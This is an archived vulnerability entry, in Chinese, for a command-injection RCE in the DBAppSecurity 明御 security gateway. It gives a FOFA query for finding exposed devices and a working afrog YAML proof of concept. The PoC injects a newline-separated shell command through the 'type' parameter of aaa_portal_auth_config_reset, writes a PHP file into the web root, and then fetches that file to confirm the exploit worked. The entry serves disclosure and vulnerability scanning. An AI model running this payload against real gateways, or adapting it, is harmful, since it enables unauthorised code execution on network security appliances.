---
title: 'dbappsecurity-aaa-portal-auth-config-reset-type-rce: 明御安全网关命令执行'
cve: ''
severity: 高危
type: ''
vendor: 安恒
product: 明御安全网关
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dbappsecurity-aaa-portal-auth-config-reset-type-rce.yaml
biupoc_url: https://poc.biu.life/ti/8CaBOkMiuIr_JXV-uFLu3EBRNaK4w0nZiqUp6-tVwV0CI8Blx8L8z8SHta69bp2sx2fONG4qCdlXcSw2UUoqMaCWrBa5jUgNT_AhWf9y0v8O4dyFNBtfoxqGQ-ccE_9T3iuis3xvvmvZChsADUU
references:
- https://lmboke.com/archives/an-heng-ming-yu-an-quan-wang-guan-aaa
- https://github.com/0day404/HV-2024-POC/blob/main/%E5%AE%89%E6%81%92%E6%98%8E%E5%BE%A1%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2342959.html
- https://github.com/Only-MrLi/POC/blob/main/%E5%AE%89%E6%81%92%E6%98%8E%E5%BE%A1%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/m0_71285176/article/details/135504237
- https://zhuanlan.zhihu.com/p/650735787
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E5%AE%89%E6%81%92-%E6%98%8E%E5%BE%A1%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3-aaa_portal_auth_local_submit-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
---

# dbappsecurity-aaa-portal-auth-config-reset-type-rce: 明御安全网关命令执行

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8CaBOkMiuIr_JXV-uFLu3EBRNaK4w0nZiqUp6-tVwV0CI8Blx8L8z8SHta69bp2sx2fONG4qCdlXcSw2UUoqMaCWrBa5jUgNT_AhWf9y0v8O4dyFNBtfoxqGQ-ccE_9T3iuis3xvvmvZChsADUU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：明御安全网关
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: title="明御安全网关"

## PoC

```yaml
id: dbappsecurity-aaa-portal-auth-config-reset-type-rce

info:
  name: 明御安全网关命令执行
  author: zan8in
  severity: critical
  verified: true
  description: |-
    fofa: title="明御安全网关"
  tags: dbappsecurity,rce
  created: 2023/12/08

set:
  randstr: randomLowercase(6)
rules:
  r0:
    request:
      method: GET
      path: /webui/?g=aaa_portal_auth_config_reset&type=%0aecho%20%27%3C%3Fphp%20echo%20%22test%20-%20Open%20source%20project%20%28github.com%2Ftest%2Ftest%29%22%3B%20phpinfo%28%29%3B%20%3F%3E%27%20%3E%3E%20%2Fusr%2Flocal%2Fwebui%2F{{randstr}}.php%0a
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /{{randstr}}.php
    expression: response.status == 200 && response.body.bcontains(b'(github.com/test/test)')
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_dbappsecurity-aaa-portal-auth-config-reset-type-rce-明御安全网关命令执行.yaml`](../../pocs/2025/2025_dbappsecurity-aaa-portal-auth-config-reset-type-rce-明御安全网关命令执行.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dbappsecurity-aaa-portal-auth-config-reset-type-rce.yaml
- https://lmboke.com/archives/an-heng-ming-yu-an-quan-wang-guan-aaa
- https://github.com/0day404/HV-2024-POC/blob/main/%E5%AE%89%E6%81%92%E6%98%8E%E5%BE%A1%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2342959.html
- https://github.com/Only-MrLi/POC/blob/main/%E5%AE%89%E6%81%92%E6%98%8E%E5%BE%A1%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/m0_71285176/article/details/135504237
- https://zhuanlan.zhihu.com/p/650735787
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E5%AE%89%E6%81%92-%E6%98%8E%E5%BE%A1%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3-aaa_portal_auth_local_submit-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
